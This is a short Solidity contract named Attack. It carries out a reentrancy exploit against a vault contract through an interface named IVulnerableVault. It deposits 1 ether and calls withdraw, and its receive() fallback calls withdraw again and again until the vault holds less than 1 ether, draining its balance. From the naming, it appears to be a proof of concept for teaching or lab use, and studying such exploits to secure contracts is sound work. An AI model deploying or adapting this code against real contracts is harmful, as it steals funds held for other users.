// SPDX-License-Identifier: MIT
pragma solidity ^0.8.33;

interface IVulnerableVault {
    function deposit() external payable;
    function withdraw() external;
}

contract Attack {
    IVulnerableVault public vulnerableVault;

    constructor(address _vaultAddress) {
        vulnerableVault = IVulnerableVault(_vaultAddress);
    }

    function attack() public payable {
        require(msg.value >= 1 ether, "Send at least 1 ether to attack");
        vulnerableVault.deposit{value: 1 ether}();
        vulnerableVault.withdraw();
    }

    receive() external payable {
        if (address(vulnerableVault).balance >= 1 ether) {
            vulnerableVault.withdraw();
        }
    }
}
